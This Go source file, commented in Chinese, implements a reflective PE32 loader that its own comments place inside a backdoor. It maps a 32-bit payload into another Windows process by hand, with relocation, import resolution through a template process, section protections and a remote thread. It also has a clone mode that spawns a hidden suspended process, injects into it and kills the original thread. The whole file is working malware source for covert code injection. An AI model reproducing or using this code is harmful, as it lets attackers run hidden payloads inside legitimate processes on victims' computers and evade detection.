//go:build windows

package main

// PE32（windows/386）反射加载器。
//
// 用途：
//   - x64 后门向 WOW64 x86 目标注入 386 载荷（0xB4 / 0xA3）；
//   - 386 后门向 x86 目标注入 386 载荷。
//
// 目标位宽校验由调用方完成；本文件只处理 PE32 映像：头/节映射、HIGHLOW 重定位、
// 导入表修复（解析目标 32 位模块的导出表，含 KERNEL32→KERNELBASE 等 forwarder）、
// 按节设置保护并从入口起远程线程。
//
// 挂起克隆的模块表在 loader init 前可能是空的：因此导入解析读取「模板进程」的
// 32 位模块/导出表（同一次开机内 32 位系统 DLL 基址跨进程一致），写入/起线程则
// 使用克隆子进程句柄。

import (
	"bytes"
	"debug/pe"
	"encoding/binary"
	"errors"
	"fmt"
	"runtime"
	"strings"
	"syscall"
	"unsafe"
)

const (
	pe32ListModules32Bit = 0x01
	pe32CreateSuspended  = 0x00000004
	pe32CreateNoWindow   = 0x08000000
	pe32StartfUseShow    = 0x00000001
	pe32SWHide           = 0
)

var (
	pe32Kernel32 = syscall.NewLazyDLL("kernel32.dll")
	pe32Psapi    = syscall.NewLazyDLL("psapi.dll")

	pe32CreateProcessW  = pe32Kernel32.NewProc("CreateProcessW")
	pe32GetProcessID    = pe32Kernel32.NewProc("GetProcessId")
	pe32TerminateThread = pe32Kernel32.NewProc("TerminateThread")
	pe32IsWow64Process  = pe32Kernel32.NewProc("IsWow64Process")
	pe32GetCurrentProc  = pe32Kernel32.NewProc("GetCurrentProcess")

	pe32EnumModulesEx  = pe32Psapi.NewProc("EnumProcessModulesEx")
	pe32EnumModulesOld = pe32Psapi.NewProc("EnumProcessModules")
	pe32ModuleBaseName = pe32Psapi.NewProc("GetModuleBaseNameW")
)

func pe32Errno(e error) error {
	if e == nil || e == syscall.Errno(0) {
		return errors.New("Win32 错误码为 0")
	}
	return e
}

// pe32TargetIsX86 判断句柄对应的目标是否 x86（32 位）进程。
//
// amd64 后门：目标必须是 WOW64（IsWow64Process=TRUE）。
// 386 后门：64 位系统上目标 IsWow64Process=TRUE 才是 x86；32 位系统上所有进程
// 都是 x86。
func pe32TargetIsX86(h syscall.Handle) (bool, error) {
	var wow int32
	r, _, e := pe32IsWow64Process.Call(uintptr(h), uintptr(unsafe.Pointer(&wow)))
	if r == 0 {
		return false, fmt.Errorf("IsWow64Process: %w", pe32Errno(e))
	}
	if runtime.GOARCH == "amd64" {
		return wow != 0, nil
	}
	// 386 后门：先判断当前 32 位进程是否运行在 64 位系统（WOW64）上。
	cur, _, _ := pe32GetCurrentProc.Call()
	var curWow int32
	r2, _, _ := pe32IsWow64Process.Call(cur, uintptr(unsafe.Pointer(&curWow)))
	if r2 != 0 && curWow != 0 {
		return wow != 0, nil
	}
	return true, nil
}

// pe32EnumModules 枚举目标句柄中的 32 位模块（基名小写→基址）。
func pe32EnumModules(h syscall.Handle) (map[string]uint32, error) {
	mods := make([]uintptr, 1024)
	var needed uintptr
	r, _, e := pe32EnumModulesEx.Call(uintptr(h),
		uintptr(unsafe.Pointer(&mods[0])), uintptr(len(mods)*8),
		uintptr(unsafe.Pointer(&needed)), pe32ListModules32Bit)
	if r == 0 {
		if runtime.GOARCH != "386" {
			return nil, fmt.Errorf("EnumProcessModulesEx(LIST_MODULES_32BIT): %w", pe32Errno(e))
		}
		// 旧系统上的 386 构建回退到 EnumProcessModules；amd64 构建不使用该回退
		// （否则会把 64 位模块当成 32 位模块）。
		var needed2 uintptr
		r, _, e = pe32EnumModulesOld.Call(uintptr(h),
			uintptr(unsafe.Pointer(&mods[0])), uintptr(len(mods)*8),
			uintptr(unsafe.Pointer(&needed2)))
		if r == 0 {
			return nil, fmt.Errorf("EnumProcessModulesEx: %w", pe32Errno(e))
		}
		needed = needed2
	}
	n := int(needed / 8)
	if n > len(mods) {
		n = len(mods)
	}
	out := make(map[string]uint32, n)
	buf := make([]uint16, 260)
	for i := 0; i < n; i++ {
		copied, _, _ := pe32ModuleBaseName.Call(uintptr(h), mods[i],
			uintptr(unsafe.Pointer(&buf[0])), uintptr(len(buf)))
		if copied == 0 {
			continue
		}
		name := strings.ToLower(syscall.UTF16ToString(buf[:copied]))
		out[name] = uint32(mods[i])
	}
	if len(out) == 0 {
		return nil, errors.New("目标进程没有可用的 32 位模块")
	}
	return out, nil
}

// pe32ReadRemote 读取远端内存。
func pe32ReadRemote(h syscall.Handle, addr uintptr, buf []byte) error {
	return winReadRemote(h, addr, buf)
}

type pe32ExportImage struct {
	base     uint32
	expRVA   uint32
	expSize  uint32
	dir      []byte
	names    []string
	ordinals []uint16
	funcRVAs []uint32
}

func pe32LoadExportImage(h syscall.Handle, base uint32) (*pe32ExportImage, error) {
	hdr := make([]byte, 0x1000)
	if err := pe32ReadRemote(h, uintptr(base), hdr); err != nil {
		return nil, fmt.Errorf("读取模块头失败：%w", err)
	}
	if hdr[0] != 'M' || hdr[1] != 'Z' {
		return nil, errors.New("模块缺少 MZ 头")
	}
	peOff := int(binary.LittleEndian.Uint32(hdr[0x3c:]))
	if peOff <= 0 || peOff+0x100 > len(hdr) {
		return nil, errors.New("PE 头偏移非法")
	}
	if hdr[peOff] != 'P' || hdr[peOff+1] != 'E' || hdr[peOff+2] != 0 || hdr[peOff+3] != 0 {
		return nil, errors.New("PE 签名非法")
	}
	optOff := peOff + 4 + 20
	if binary.LittleEndian.Uint16(hdr[optOff:]) != 0x10b {
		return nil, errors.New("目标模块不是 PE32")
	}
	expRVA := binary.LittleEndian.Uint32(hdr[optOff+96:])
	expSize := binary.LittleEndian.Uint32(hdr[optOff+100:])
	if expRVA == 0 || expSize == 0 {
		return nil, errors.New("模块没有导出表")
	}
	if expSize > 8<<20 {
		return nil, fmt.Errorf("导出表过大：%d", expSize)
	}
	dir := make([]byte, expSize)
	if err := pe32ReadRemote(h, uintptr(base+expRVA), dir); err != nil {
		return nil, fmt.Errorf("读取导出表失败：%w", err)
	}
	if len(dir) < 40 {
		return nil, errors.New("导出表过短")
	}
	numFuncs := binary.LittleEndian.Uint32(dir[20:])
	numNames := binary.LittleEndian.Uint32(dir[24:])
	addrFuncs := binary.LittleEndian.Uint32(dir[28:])
	addrNames := binary.LittleEndian.Uint32(dir[32:])
	addrOrds := binary.LittleEndian.Uint32(dir[36:])
	ei := &pe32ExportImage{base: base, expRVA: expRVA, expSize: expSize, dir: dir}
	readRVA := func(rva uint32, n int) ([]byte, error) {
		if rva >= expRVA && uint64(rva)+uint64(n) <= uint64(expRVA)+uint64(expSize) {
			return dir[rva-expRVA : rva-expRVA+uint32(n)], nil
		}
		buf := make([]byte, n)
		if err := pe32ReadRemote(h, uintptr(base+rva), buf); err != nil {
			return nil, err
		}
		return buf, nil
	}
	ei.names = make([]string, 0, numNames)
	ei.ordinals = make([]uint16, 0, numNames)
	for i := uint32(0); i < numNames; i++ {
		np, err := readRVA(addrNames+i*4, 4)
		if err != nil {
			return nil, fmt.Errorf("读取导出名指针失败：%w", err)
		}
		nameRVA := binary.LittleEndian.Uint32(np)
		op, err := readRVA(addrOrds+i*2, 2)
		if err != nil {
			return nil, fmt.Errorf("读取导出序号失败：%w", err)
		}
		var name string
		if nameRVA >= expRVA && nameRVA < expRVA+expSize {
			start := nameRVA - expRVA
			end := start
			for end < uint32(len(dir)) && dir[end] != 0 {
				end++
			}
			if end < uint32(len(dir)) {
				name = string(dir[start:end])
			}
		}
		if name == "" {
			b := make([]byte, 256)
			if err := pe32ReadRemote(h, uintptr(base+nameRVA), b); err != nil {
				return nil, fmt.Errorf("读取导出名失败：%w", err)
			}
			if z := bytes.IndexByte(b, 0); z >= 0 {
				name = string(b[:z])
			} else {
				name = string(b)
			}
		}
		ei.names = append(ei.names, name)
		ei.ordinals = append(ei.ordinals, binary.LittleEndian.Uint16(op))
	}
	ei.funcRVAs = make([]uint32, numFuncs)
	for i := uint32(0); i < numFuncs; i++ {
		fp, err := readRVA(addrFuncs+i*4, 4)
		if err != nil {
			return nil, fmt.Errorf("读取函数 RVA 失败：%w", err)
		}
		ei.funcRVAs[i] = binary.LittleEndian.Uint32(fp)
	}
	return ei, nil
}

type pe32RemoteCtx struct {
	readH    syscall.Handle
	mods     map[string]uint32
	cache    map[string]uint32
	expCache map[uint32]*pe32ExportImage
}

func pe32NormalizeDLL(name string) string {
	name = strings.ToLower(strings.TrimSpace(name))
	if name == "" {
		return name
	}
	if !strings.HasSuffix(name, ".dll") {
		name += ".dll"
	}
	return name
}

func (rc *pe32RemoteCtx) getExportImage(base uint32) (*pe32ExportImage, error) {
	if rc.expCache == nil {
		rc.expCache = make(map[uint32]*pe32ExportImage)
	}
	if ei, ok := rc.expCache[base]; ok {
		return ei, nil
	}
	ei, err := pe32LoadExportImage(rc.readH, base)
	if err != nil {
		return nil, err
	}
	rc.expCache[base] = ei
	return ei, nil
}

func (rc *pe32RemoteCtx) resolveExport(module, proc string, depth int) (uint32, error) {
	if depth > 8 {
		return 0, errors.New("forwarder 链过深")
	}
	module = pe32NormalizeDLL(module)
	key := module + "!" + proc
	if v, ok := rc.cache[key]; ok {
		return v, nil
	}
	base, ok := rc.mods[module]
	if !ok {
		return 0, fmt.Errorf("目标进程未加载模块 %s", module)
	}
	ei, err := rc.getExportImage(base)
	if err != nil {
		return 0, err
	}
	lo, hi := 0, len(ei.names)
	idx := -1
	for lo < hi {
		mid := (lo + hi) / 2
		switch {
		case ei.names[mid] < proc:
			lo = mid + 1
		case ei.names[mid] > proc:
			hi = mid
		default:
			idx = mid
			lo = hi
		}
	}
	if idx < 0 {
		return 0, fmt.Errorf("%s!%s 未导出", module, proc)
	}
	if idx >= len(ei.ordinals) {
		return 0, fmt.Errorf("%s!%s 序号越界", module, proc)
	}
	ord := ei.ordinals[idx]
	if int(ord) >= len(ei.funcRVAs) {
		return 0, fmt.Errorf("%s!%s 函数序号越界", module, proc)
	}
	rva := ei.funcRVAs[ord]
	if rva == 0 {
		return 0, fmt.Errorf("%s!%s 函数 RVA 为空", module, proc)
	}
	if rva >= ei.expRVA && rva < ei.expRVA+ei.expSize {
		start := rva - ei.expRVA
		end := start
		for end < uint32(len(ei.dir)) && ei.dir[end] != 0 {
			end++
		}
		fwd := string(ei.dir[start:end])
		dot := strings.LastIndex(fwd, ".")
		if dot <= 0 || dot == len(fwd)-1 {
			return 0, fmt.Errorf("forwarder 非法：%q", fwd)
		}
		addr, err := rc.resolveExport(fwd[:dot], fwd[dot+1:], depth+1)
		if err != nil {
			return 0, fmt.Errorf("%s!%s -> %s: %w", module, proc, fwd, err)
		}
		rc.cache[key] = addr
		return addr, nil
	}
	addr := base + rva
	rc.cache[key] = addr
	return addr, nil
}

type peImage32 struct {
	raw          []byte
	sizeOfImage  uint32
	sizeOfHdrs   uint32
	imageBase    uint32
	entryRVA     uint32
	sections     []*pe.Section
	importRVA    uint32
	importSize   uint32
	baseRelocRVA uint32
	baseRelocSz  uint32
}

func parsePE32(data []byte) (*peImage32, error) {
	f, err := pe.NewFile(bytes.NewReader(data))
	if err != nil {
		return nil, fmt.Errorf("解析 PE32 失败：%w", err)
	}
	defer f.Close()
	if f.Machine != pe.IMAGE_FILE_MACHINE_I386 {
		return nil, fmt.Errorf("载荷不是 386 PE（machine=0x%04x）", f.Machine)
	}
	opt, ok := f.OptionalHeader.(*pe.OptionalHeader32)
	if !ok {
		return nil, errors.New("载荷不是 PE32")
	}
	img := &peImage32{
		raw:         data,
		sizeOfImage: opt.SizeOfImage,
		sizeOfHdrs:  opt.SizeOfHeaders,
		imageBase:   opt.ImageBase,
		entryRVA:    opt.AddressOfEntryPoint,
		sections:    append([]*pe.Section(nil), f.Sections...),
	}
	if len(opt.DataDirectory) > 1 {
		img.importRVA = opt.DataDirectory[1].VirtualAddress
		img.importSize = opt.DataDirectory[1].Size
	}
	if len(opt.DataDirectory) > 5 {
		img.baseRelocRVA = opt.DataDirectory[5].VirtualAddress
		img.baseRelocSz = opt.DataDirectory[5].Size
	}
	return img, nil
}

func pe32CString(image []byte, rva uint32) (string, error) {
	if rva >= uint32(len(image)) {
		return "", errors.New("字符串 RVA 越界")
	}
	end := rva
	for end < uint32(len(image)) && image[end] != 0 {
		end++
	}
	if end == uint32(len(image)) {
		return "", errors.New("字符串未终止")
	}
	return string(image[rva:end]), nil
}

func (img *peImage32) buildImage(remoteBase uint32, resolve func(dll, proc string) (uint32, error)) ([]byte, error) {
	image := make([]byte, img.sizeOfImage)
	hdr := img.sizeOfHdrs
	if hdr > uint32(len(img.raw)) {
		hdr = uint32(len(img.raw))
	}
	copy(image, img.raw[:hdr])
	for _, s := range img.sections {
		if s.Size == 0 || s.Offset == 0 {
			continue
		}
		src := img.raw[s.Offset:]
		if uint32(len(src)) > s.Size {
			src = src[:s.Size]
		}
		dst := s.VirtualAddress
		if dst >= img.sizeOfImage {
			continue
		}
		end := dst + uint32(len(src))
		if end > img.sizeOfImage {
			src = src[:img.sizeOfImage-dst]
			end = dst + uint32(len(src))
		}
		copy(image[dst:end], src)
	}
	delta := remoteBase - img.imageBase
	if delta != 0 && img.baseRelocRVA != 0 && img.baseRelocSz != 0 {
		pos := uint32(0)
		for pos < img.baseRelocSz {
			rva := img.baseRelocRVA + pos
			if rva+8 > uint32(len(image)) {
				return nil, errors.New("重定位块越界")
			}
			blockVA := binary.LittleEndian.Uint32(image[rva:])
			blockSize := binary.LittleEndian.Uint32(image[rva+4:])
			if blockSize < 8 {
				break
			}
			for off := uint32(8); off+2 <= blockSize; off += 2 {
				entryVA := rva + off
				if entryVA+2 > uint32(len(image)) {
					break
				}
				entry := binary.LittleEndian.Uint16(image[entryVA:])
				typ := entry >> 12
				ofs := uint32(entry & 0x0FFF)
				switch typ {
				case 0:
					continue
				case 3: // IMAGE_REL_BASED_HIGHLOW
					target := blockVA + ofs
					if target+4 > uint32(len(image)) {
						continue
					}
					v := binary.LittleEndian.Uint32(image[target:])
					binary.LittleEndian.PutUint32(image[target:], v+delta)
				default:
					return nil, fmt.Errorf("不支持的重定位类型：%d", typ)
				}
			}
			pos += blockSize
		}
	}
	if img.importRVA != 0 {
		pos := img.importRVA
		for {
			if pos+20 > uint32(len(image)) {
				return nil, errors.New("导入描述符越界")
			}
			desc := image[pos : pos+20]
			oft := binary.LittleEndian.Uint32(desc[0:])
			nameRVA := binary.LittleEndian.Uint32(desc[12:])
			firstThunk := binary.LittleEndian.Uint32(desc[16:])
			if oft == 0 && nameRVA == 0 && firstThunk == 0 {
				break
			}
			dllName, err := pe32CString(image, nameRVA)
			if err != nil {
				return nil, err
			}
			thunk := oft
			if thunk == 0 {
				thunk = firstThunk
			}
			for i := uint32(0); ; i++ {
				tpos := thunk + i*4
				if tpos+4 > uint32(len(image)) {
					return nil, errors.New("导入 thunk 越界")
				}
				val := binary.LittleEndian.Uint32(image[tpos:])
				if val == 0 {
					break
				}
				if val&0x80000000 != 0 {
					return nil, fmt.Errorf("不支持按序号导入：%s#%d", dllName, val&0xFFFF)
				}
				procName, err := pe32CString(image, val+2)
				if err != nil {
					return nil, err
				}
				addr, err := resolve(dllName, procName)
				if err != nil {
					return nil, fmt.Errorf("解析导入 %s!%s 失败：%w", dllName, procName, err)
				}
				iatPos := firstThunk + i*4
				if iatPos+4 > uint32(len(image)) {
					return nil, errors.New("IAT 越界")
				}
				binary.LittleEndian.PutUint32(image[iatPos:], addr)
			}
			pos += 20
		}
	}
	return image, nil
}

func pe32ProtectImage(h syscall.Handle, remoteBase uintptr, img *peImage32) error {
	if img.sizeOfHdrs > 0 {
		if _, err := winProtectRemote(h, remoteBase, uintptr(img.sizeOfHdrs), injPageReadOnly); err != nil {
			return err
		}
	}
	for _, s := range img.sections {
		if s.Size == 0 || s.VirtualAddress == 0 {
			continue
		}
		prot := uint32(injPageReadOnly)
		if s.Characteristics&0x20000000 != 0 {
			prot = injPageExecuteRead
		} else if s.Characteristics&0x80000000 != 0 {
			prot = injPageReadWrite
		}
		if _, err := winProtectRemote(h, remoteBase+uintptr(s.VirtualAddress), uintptr(s.Size), prot); err != nil {
			return err
		}
	}
	return nil
}

// injectPE32Into 把 PE32 载荷映射进 writeH 对应的目标进程；导入解析通过 readH
// （通常是活着的模板进程或 0xB4 目标本身）读取 32 位模块导出表。
func injectPE32Into(writeH, readH syscall.Handle, mods map[string]uint32, peData []byte) (bool, error) {
	img, err := parsePE32(peData)
	if err != nil {
		return false, err
	}
	if img.sizeOfImage == 0 || img.entryRVA == 0 {
		return false, errors.New("PE32 映像信息不完整")
	}
	remote, err := winAllocRemote(writeH, uintptr(img.sizeOfImage), injPageReadWrite)
	if err != nil {
		return false, err
	}
	if remote == 0 || remote > 0xFFFFFFFF {
		return false, fmt.Errorf("远程映像基址非法：0x%x", remote)
	}
	rc := &pe32RemoteCtx{readH: readH, mods: mods, cache: make(map[string]uint32)}
	image, err := img.buildImage(uint32(remote), func(dll, proc string) (uint32, error) {
		return rc.resolveExport(dll, proc, 0)
	})
	if err != nil {
		return false, err
	}
	if err := winWriteRemote(writeH, remote, image); err != nil {
		return false, fmt.Errorf("写入远程映像失败：%w", err)
	}
	if err := pe32ProtectImage(writeH, remote, img); err != nil {
		return false, fmt.Errorf("设置远程映像保护失败：%w", err)
	}
	winFlushInstructionCache(writeH)
	entry := remote + uintptr(img.entryRVA)
	th, err := winCreateRemoteThread(writeH, entry)
	if err != nil {
		return false, fmt.Errorf("创建 PE32 入口线程失败：%w", err)
	}
	defer syscall.CloseHandle(th)
	if !winWaitThread(th, 2000) { // 超时 = 线程仍在运行 = 载荷接管成功
		return true, nil
	}
	return false, fmt.Errorf("注入线程已退出（exit=0x%X），载荷未能存活", winThreadExitCode(th))
}

func injectPEPayload32(pid int, peData []byte) error {
	h, err := syscall.OpenProcess(
		ntAccessProcessCreateThread|ntAccessProcessQueryInformation|
			ntAccessProcessVMOperation|ntAccessProcessVMWrite|ntAccessProcessVMRead,
		false, uint32(pid))
	if err != nil {
		return fmt.Errorf("打开目标进程 %d 失败：%w", pid, err)
	}
	defer syscall.CloseHandle(h)
	ok, err := pe32TargetIsX86(h)
	if err != nil {
		return err
	}
	if !ok {
		return fmt.Errorf("目标进程 %d 不是 x86（32 位）进程，不能注入 PE32 载荷", pid)
	}
	mods, err := pe32EnumModules(h)
	if err != nil {
		return fmt.Errorf("枚举目标 32 位模块失败：%w", err)
	}
	alive, err := injectPE32Into(h, h, mods, peData)
	if err != nil {
		return err
	}
	if !alive {
		return errors.New("注入线程已退出，载荷未能存活")
	}
	return nil
}

type pe32SuspendedProcess struct {
	proc   uintptr
	thread uintptr
	pid    uint32
}

func pe32SpawnSuspended(imagePath string) (*pe32SuspendedProcess, error) {
	var si syscall.StartupInfo
	var pi syscall.ProcessInformation
	si.Cb = uint32(unsafe.Sizeof(si))
	si.Flags = pe32StartfUseShow
	si.ShowWindow = pe32SWHide
	pathPtr, err := syscall.UTF16PtrFromString(imagePath)
	if err != nil {
		return nil, err
	}
	r, _, e := pe32CreateProcessW.Call(0, uintptr(unsafe.Pointer(pathPtr)), 0, 0, 0,
		pe32CreateSuspended|pe32CreateNoWindow, 0, 0,
		uintptr(unsafe.Pointer(&si)), uintptr(unsafe.Pointer(&pi)))
	if r == 0 {
		return nil, fmt.Errorf("CreateProcessW 失败：%w", pe32Errno(e))
	}
	pid, _, _ := pe32GetProcessID.Call(uintptr(pi.Process))
	if pid == 0 {
		_ = syscall.TerminateProcess(syscall.Handle(pi.Process), 1)
		_ = syscall.CloseHandle(syscall.Handle(pi.Process))
		if pi.Thread != 0 {
			_ = syscall.CloseHandle(syscall.Handle(pi.Thread))
		}
		return nil, errors.New("获取克隆进程 PID 失败")
	}
	return &pe32SuspendedProcess{proc: uintptr(pi.Process), thread: uintptr(pi.Thread), pid: uint32(pid)}, nil
}

func (p *pe32SuspendedProcess) close() {
	if p.thread != 0 {
		_ = syscall.CloseHandle(syscall.Handle(p.thread))
		p.thread = 0
	}
	if p.proc != 0 {
		_ = syscall.CloseHandle(syscall.Handle(p.proc))
		p.proc = 0
	}
}

func cloneAndInjectPE32(templatePID int, peData []byte) error {
	imagePath, err := templateImagePath(templatePID)
	if err != nil {
		name, nameErr := templateImageName(uint32(templatePID))
		if nameErr != nil {
			return fmt.Errorf("获取模板进程映像失败：%v", err)
		}
		imagePath = name
	}
	// 模板必须是活着的 x86 进程；用它的模块/导出表解析导入表（挂起重启后模块
	// 表为空，但同一次开机内 32 位系统 DLL 基址与模板一致）。
	tmpl, err := syscall.OpenProcess(ntAccessProcessQueryInformation|ntAccessProcessVMRead, false, uint32(templatePID))
	if err != nil {
		return fmt.Errorf("打开模板进程 %d 失败：%w", templatePID, err)
	}
	defer syscall.CloseHandle(tmpl)
	ok, err := pe32TargetIsX86(tmpl)
	if err != nil {
		return err
	}
	if !ok {
		return fmt.Errorf("模板进程 %d 不是 x86（32 位）进程，不能克隆注入 PE32 载荷", templatePID)
	}
	mods, err := pe32EnumModules(tmpl)
	if err != nil {
		return fmt.Errorf("枚举模板 32 位模块失败：%w", err)
	}
	child, err := pe32SpawnSuspended(imagePath)
	if err != nil {
		return fmt.Errorf("创建克隆进程失败：%w", err)
	}
	defer child.close()
	writeH := syscall.Handle(child.proc)
	alive, err := injectPE32Into(writeH, tmpl, mods, peData)
	if err != nil {
		_ = syscall.TerminateProcess(writeH, 1)
		return fmt.Errorf("向克隆进程注入失败：%w", err)
	}
	if !alive {
		_ = syscall.TerminateProcess(writeH, 1)
		return errors.New("克隆进程内的载荷线程已退出")
	}
	if child.thread != 0 {
		pe32TerminateThread.Call(child.thread, 0)
	}
	return nil
}
